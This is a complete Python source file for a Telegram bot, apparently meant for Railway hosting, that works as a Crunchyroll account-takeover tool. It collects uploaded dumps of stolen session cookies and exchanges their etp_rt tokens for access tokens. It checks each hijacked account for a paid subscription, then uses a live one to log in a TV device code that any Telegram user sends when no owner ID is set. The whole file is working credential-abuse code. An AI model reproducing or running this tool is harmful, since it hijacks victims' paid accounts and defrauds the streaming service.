#!/usr/bin/env python3
"""
HawkinsCrunchyroll_bot — Telegram Bot + Zero-Scan Cookie Upload + Live TV Activation + Debugger
"""

import os
import re
import io
import sys
import json
import uuid
import base64
import shutil
import zipfile
import logging
import threading
from pathlib import Path
from typing import Tuple, Optional, Dict

import requests
import uvicorn
from fastapi import FastAPI
from telegram import Update
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

requests.packages.urllib3.disable_warnings()

# ==============================================================================
# 1. CONFIGURATION & ENV VARIABLES
# ==============================================================================
# Railway Variables mein BOT_TOKEN aur OWNER_ID set karein (ya yahan fallback daalein)
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_TELEGRAM_BOT_TOKEN_HERE").strip()
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))  # Apna Telegram numeric ID daalein (0 = sabke liye open)

DEBUG = True
BASE_DIR = Path(__file__).resolve().parent
SAVED_COOKIES_DIR = BASE_DIR / "saved_cookies"
WORKING_COOKIES_DIR = BASE_DIR / "working_cookies"
DEAD_COOKIES_DIR = BASE_DIR / "dead_cookies"

for d in (SAVED_COOKIES_DIR, WORKING_COOKIES_DIR, DEAD_COOKIES_DIR):
    d.mkdir(parents=True, exist_ok=True)

LOG_FILE = BASE_DIR / "debug_tv.log"
logging.basicConfig(
    level=logging.DEBUG if DEBUG else logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(sys.stdout),
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
    ],
)
log = logging.getLogger("HawkinsCrunchyBot")

# Crunchyroll API Endpoints
TOKEN_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ME_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUBS_V4_URL = "https://beta-api.crunchyroll.com/subs/v4/accounts/{account_id}/subscriptions"
SUBS_3P_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/third_party_products"
TV_ACTIVATE_URL = "https://www.crunchyroll.com/auth/v1/device"
BASIC_AUTH = "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6"

SESSION = requests.Session()
ADAPTER = requests.adapters.HTTPAdapter(pool_connections=20, pool_maxsize=20, max_retries=0)
SESSION.mount("https://", ADAPTER)


# ==============================================================================
# 2. SMART COOKIE PARSER & ZERO-SCAN UPLOAD
# ==============================================================================
def parse_cookies_smart(content: str, filename: str = "") -> Dict[str, str]:
    cookies = {}
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith(("#", "//")):
            if line.startswith("#HttpOnly_"):
                line = line[10:]
            else:
                continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = parts[6].strip()
        elif len(parts) >= 2 and parts[0].strip():
            cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith("{"):
            for pair in line.split(";"):
                if "=" in pair:
                    k, _, v = pair.strip().partition("=")
                    if k.strip() and v.strip():
                        cookies[k.strip()] = v.strip()

    if "etp_rt" not in cookies:
        for pat in [
            r'etp_rt[=\s]+([a-f0-9-]{36})',
            r'etp_rt["\']?\s*:\s*["\']([^"\']+)',
            r'rt_id["\']?\s*:\s*["\']([^"\']+)',
        ]:
            m = re.search(pat, content, re.IGNORECASE)
            if m and len(m.group(1).strip()) >= 20:
                cookies["etp_rt"] = m.group(1).strip()
                break

    jwt_match = re.search(r'etp_jwt[=\s":]+(eyJ[^\s;"\']+)', content)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        try:
            payload = jwt_val.split(".")[1]
            payload += "=" * (4 - len(payload) % 4)
            data = json.loads(base64.b64decode(payload))
            if data.get("rt_id") and "etp_rt" not in cookies:
                cookies["etp_rt"] = data["rt_id"]
            if data.get("device_id") and "device_id" not in cookies:
                cookies["device_id"] = data["device_id"]
        except Exception:
            pass

    uuid_pat = r'\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b'
    if "etp_rt" not in cookies and filename:
        m = re.search(uuid_pat, filename, re.IGNORECASE)
        if m:
            cookies["etp_rt"] = m.group(1)
    if "etp_rt" not in cookies:
        matches = re.findall(uuid_pat, content, re.IGNORECASE)
        if matches:
            cookies["etp_rt"] = matches[0]

    return cookies


def save_uploaded_bytes(filename: str, raw_bytes: bytes) -> Dict[str, int]:
    """Zero-scan save: Bina API check kiye seedha saved_cookies mein dalta hai."""
    saved_count = 0
    skipped_count = 0
    valid_exts = (".txt", ".lce", ".json")

    def _store_single(name: str, raw_text: str):
        nonlocal saved_count, skipped_count
        parsed = parse_cookies_smart(raw_text, name)
        etp = parsed.get("etp_rt")
        if not etp:
            skipped_count += 1
            return

        short_id = etp[:12]
        for existing in list(SAVED_COOKIES_DIR.glob("*.txt")) + list(WORKING_COOKIES_DIR.glob("*.txt")):
            if short_id in existing.name:
                skipped_count += 1
                return

        clean_name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", Path(name).stem)
        dest = SAVED_COOKIES_DIR / f"{clean_name}_{short_id}.txt"
        dest.write_text(raw_text, encoding="utf-8")
        saved_count += 1

    if filename.lower().endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
            for member in zf.namelist():
                if member.lower().endswith(valid_exts) and not member.startswith("__MACOSX"):
                    content = zf.read(member).decode("utf-8", errors="ignore")
                    _store_single(os.path.basename(member), content)
    else:
        content = raw_bytes.decode("utf-8", errors="ignore")
        _store_single(filename, content)

    return {
        "saved": saved_count,
        "skipped": skipped_count,
        "unchecked": len(list(SAVED_COOKIES_DIR.glob("*.txt"))),
        "working": len(list(WORKING_COOKIES_DIR.glob("*.txt"))),
    }


# ==============================================================================
# 3. LIVE CHECKER & TV ACTIVATOR WITH DEBUGGER
# ==============================================================================
def check_single_cookie_live(file_path: Path) -> Tuple[bool, Optional[Dict], str]:
    filename = file_path.name
    content = file_path.read_text(encoding="utf-8", errors="ignore")
    jar = parse_cookies_smart(content, filename)
    etp = jar.get("etp_rt")

    if not etp:
        return False, None, "NO_ETP_RT"

    dev_id = jar.get("device_id") or str(uuid.uuid4())
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"

    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Authorization": BASIC_AUTH,
        "Etp-Anonymous-Id": dev_id,
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = f"device_id={dev_id}&device_type=Firefox%20on%20Windows&grant_type=etp_rt_cookie"
    slim_cookies = {"etp_rt": etp}
    if "device_id" in jar:
        slim_cookies["device_id"] = jar["device_id"]

    try:
        r_tok = SESSION.post(TOKEN_URL, headers=headers, data=data, cookies=slim_cookies, timeout=10)
        if r_tok.status_code != 200:
            log.debug(f"[CHECK:{filename}] Token HTTP {r_tok.status_code}: {r_tok.text[:150]}")
            return False, None, f"TOKEN_HTTP_{r_tok.status_code}"

        tok_json = r_tok.json()
        access_token = tok_json.get("access_token")
        account_id = tok_json.get("account_id")
        if not access_token or not account_id:
            return False, None, "NO_ACCESS_TOKEN"

        auth_headers = {"Authorization": f"Bearer {access_token}", "User-Agent": ua, "Accept": "application/json"}
        r_me = SESSION.get(ME_URL, headers=auth_headers, timeout=10)
        if r_me.status_code != 200:
            return False, None, f"ME_HTTP_{r_me.status_code}"

        me = r_me.json()
        email = me.get("email", "unknown")
        ext_id = me.get("external_id", "")

        # Check Primary Subscriptions (v4)
        r_sub = SESSION.get(SUBS_V4_URL.format(account_id=account_id), headers=auth_headers, timeout=12)
        if r_sub.status_code == 200:
            subs = r_sub.json().get("subscriptions") or []
            if subs:
                cur = next((s for s in subs if s.get("current")), subs[0])
                plan = cur.get("plan") or {}
                nxt = cur.get("nextRenewalDate") or ""
                expiry = nxt.split("T")[0] if nxt else "N/A"
                if not cur.get("onHold") and not plan.get("onHold"):
                    tier = plan.get("tier") or {}
                    plan_name = tier.get("text") or tier.get("value") or "Premium"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "device_id": dev_id,
                    }, "VALID_V4"

        # Check 3rd-Party Channel Subscriptions
        if ext_id:
            r_3p = SESSION.get(SUBS_3P_URL.format(external_id=ext_id), headers=auth_headers, timeout=10)
            if r_3p.status_code == 200:
                items = r_3p.json().get("items") or []
                if items:
                    item = items[0]
                    prod = item.get("product") or {}
                    plan_name = prod.get("name") or item.get("name") or "Channel Sub"
                    expiry = (item.get("expiration_date") or "")[:10] or "N/A"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "device_id": dev_id,
                    }, "VALID_3P"

        return False, None, f"FREE_ACCOUNT ({email})"

    except Exception as e:
        log.error(f"[CHECK:{filename}] Exception: {e}")
        return False, None, f"EXCEPTION: {str(e)[:40]}"


def activate_tv_code(access_token: str, user_code: str, device_id: str = None) -> Tuple[bool, Dict]:
    clean_code = re.sub(r'[^A-Z0-9]', '', user_code.strip().upper())
    anon_id = device_id or str(uuid.uuid4())

    debug_info = {
        "code": clean_code,
        "anon_id": anon_id,
        "status_code": None,
        "response_body": None,
        "error": None,
    }

    if len(clean_code) < 5:
        debug_info["error"] = "Invalid code length"
        return False, debug_info

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        "Accept": "application/json, text/plain, */*",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/activate",
        "ETP-Anonymous-Id": anon_id,
    }

    try:
        resp = SESSION.post(TV_ACTIVATE_URL, headers=headers, json={"user_code": clean_code}, timeout=15)
        debug_info["status_code"] = resp.status_code
        debug_info["response_body"] = resp.text[:350]
        log.debug(f"[TV-DEBUG] Code: {clean_code} | HTTP {resp.status_code} | Body: {resp.text[:250]}")

        if resp.status_code in (200, 204):
            return True, debug_info

        err_msg = f"HTTP {resp.status_code}"
        try:
            ej = resp.json()
            c = ej.get("code") or ej.get("error") or ej.get("message")
            if c:
                err_msg = f"{err_msg} ({c})"
        except Exception:
            pass
        debug_info["error"] = err_msg
        return False, debug_info

    except Exception as e:
        debug_info["error"] = str(e)
        log.exception(f"[TV-DEBUG] Crash: {e}")
        return False, debug_info


def activate_tv_from_pool(user_code: str) -> Dict:
    pool_files = sorted(WORKING_COOKIES_DIR.glob("*.txt")) + sorted(SAVED_COOKIES_DIR.glob("*.txt"))
    log.info(f"[TV-POOL] Activating '{user_code}' | Available files: {len(pool_files)}")

    if not pool_files:
        return {
            "success": False,
            "message": "⚠️ Cookie pool khaali hai! Pehle `.txt` ya `.zip` file bhej kar cookies upload karein.",
            "debug": {"error": "Empty pool"},
        }

    scanned = 0
    for fp in pool_files:
        scanned += 1
        is_valid, acc_info, reason = check_single_cookie_live(fp)

        if not is_valid:
            log.info(f"[TV-POOL] [{scanned}] {fp.name} -> {reason} (Moved to dead_cookies)")
            shutil.move(str(fp), str(DEAD_COOKIES_DIR / fp.name))
            continue

        if fp.parent == SAVED_COOKIES_DIR:
            shutil.move(str(fp), str(WORKING_COOKIES_DIR / fp.name))

        tv_ok, tv_debug = activate_tv_code(
            access_token=acc_info["access_token"],
            user_code=user_code,
            device_id=acc_info.get("device_id"),
        )

        if tv_ok:
            return {
                "success": True,
                "message": (
                    f"🎉 **TV Login Successful!**\n\n"
                    f"📺 **TV Code:** `{tv_debug['code']}`\n"
                    f"📧 **Account:** `{acc_info['email']}`\n"
                    f"💎 **Plan:** `{acc_info['plan']}`\n"
                    f"📅 **Expiry:** `{acc_info['expiry']}`\n"
                    f"🔍 **Cookies Scanned:** `{scanned}`"
                ),
                "debug": tv_debug,
            }

        if tv_debug.get("status_code") in (400, 404):
            return {
                "success": False,
                "message": (
                    f"❌ **TV Code Invalid ya Expire ho gaya hai!**\n\n"
                    f"🛠 **Debug Info:**\n"
                    f"• Status: `HTTP {tv_debug['status_code']}`\n"
                    f"• Response: `{tv_debug['response_body']}`"
                ),
                "debug": tv_debug,
            }

    return {
        "success": False,
        "message": f"❌ Saari `{scanned}` cookies scan ho gayin, koi active paid account nahi mila.",
        "debug": {"error": "All cookies exhausted"},
    }


# ==============================================================================
# 4. TELEGRAM BOT HANDLERS
# ==============================================================================
def is_authorized(user_id: int) -> bool:
    return OWNER_ID == 0 or user_id == OWNER_ID


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    unchecked = len(list(SAVED_COOKIES_DIR.glob("*.txt")))
    working = len(list(WORKING_COOKIES_DIR.glob("*.txt")))
    dead = len(list(DEAD_COOKIES_DIR.glob("*.txt")))

    msg = (
        "🍿 **Hawkins Crunchyroll TV Bot Ready!**\n\n"
        f"📦 **Unchecked Pool:** `{unchecked}`\n"
        f"✅ **Verified Live:** `{working}`\n"
        f"💀 **Dead Moved:** `{dead}`\n\n"
        "**Commands:**\n"
        "• Seedha `.txt` ya `.zip` file bhejein → **Zero-Scan Save**\n"
        "• `/tv ABCD12` → Live cookie scan karke TV login karega\n"
        "• `/stats` → Pool status dekhein\n"
        "• `/debug` → Last TV activation debug logs dekhein"
    )
    await update.message.reply_text(msg, parse_mode="Markdown")


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    unchecked = len(list(SAVED_COOKIES_DIR.glob("*.txt")))
    working = len(list(WORKING_COOKIES_DIR.glob("*.txt")))
    dead = len(list(DEAD_COOKIES_DIR.glob("*.txt")))
    await update.message.reply_text(
        f"📊 **Pool Status**\n\n"
        f"• Unchecked: `{unchecked}`\n"
        f"• Live Working: `{working}`\n"
        f"• Dead: `{dead}`",
        parse_mode="Markdown",
    )


async def cmd_tv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ TV Code likhein! Example: `/tv ABCD12`", parse_mode="Markdown")
        return

    tv_code = context.args[0].strip()
    status_msg = await update.message.reply_text(
        f"🔍 Pool se live cookie scan karke `{tv_code.upper()}` activate kar raha hoon...",
        parse_mode="Markdown",
    )

    result = activate_tv_from_pool(tv_code)
    await status_msg.edit_text(result["message"], parse_mode="Markdown")


async def cmd_debug(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not LOG_FILE.exists():
        await update.message.reply_text("Abhi koi debug log nahi hai.")
        return
    lines = LOG_FILE.read_text(encoding="utf-8", errors="ignore").splitlines()[-20:]
    text = "\n".join(lines) or "Log empty"
    await update.message.reply_text(f"🛠 **Last Debug Logs:**\n```\n{text[-3500:]}\n```", parse_mode="Markdown")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("⛔ Sirf Owner cookies upload kar sakta hai.")
        return

    doc = update.message.document
    fname = doc.file_name or "cookies.txt"
    if not fname.lower().endswith((".txt", ".zip", ".json", ".lce")):
        await update.message.reply_text("⚠️ Sirf `.txt`, `.zip`, `.json`, ya `.lce` file bhejein.")
        return

    tg_file = await doc.get_file()
    raw_bytes = await tg_file.download_as_bytearray()
    res = save_uploaded_bytes(fname, bytes(raw_bytes))

    await update.message.reply_text(
        f"📥 **Zero-Scan Upload Complete!**\n\n"
        f"✅ **Saved:** `{res['saved']}`\n"
        f"⏭ **Skipped (Duplicate/No etp_rt):** `{res['skipped']}`\n"
        f"📦 **Total Pool:** `{res['unchecked'] + res['working']}`",
        parse_mode="Markdown",
    )


# ==============================================================================
# 5. HEALTHCHECK WEB SERVER (Railway Port Bind ke liye)
# ==============================================================================
web_app = FastAPI()


@web_app.get("/")
def health():
    return {"status": "running", "bot": "HawkinsCrunchyroll_bot"}


def run_health_server():
    port = int(os.environ.get("PORT", 8080))
    uvicorn.run(web_app, host="0.0.0.0", port=port, log_level="warning")


# ==============================================================================
# 6. MAIN ENTRYPOINT
# ==============================================================================
def main():
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_TELEGRAM_BOT_TOKEN_HERE":
        log.error("❌ BOT_TOKEN missing! Railway Variables mein BOT_TOKEN set karein.")
        sys.exit(1)

    # Background health server taaki Railway port check fail na ho
    threading.Thread(target=run_health_server, daemon=True).start()

    log.info("🚀 Starting HawkinsCrunchyroll_bot polling...")
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("debug", cmd_debug))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))

    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
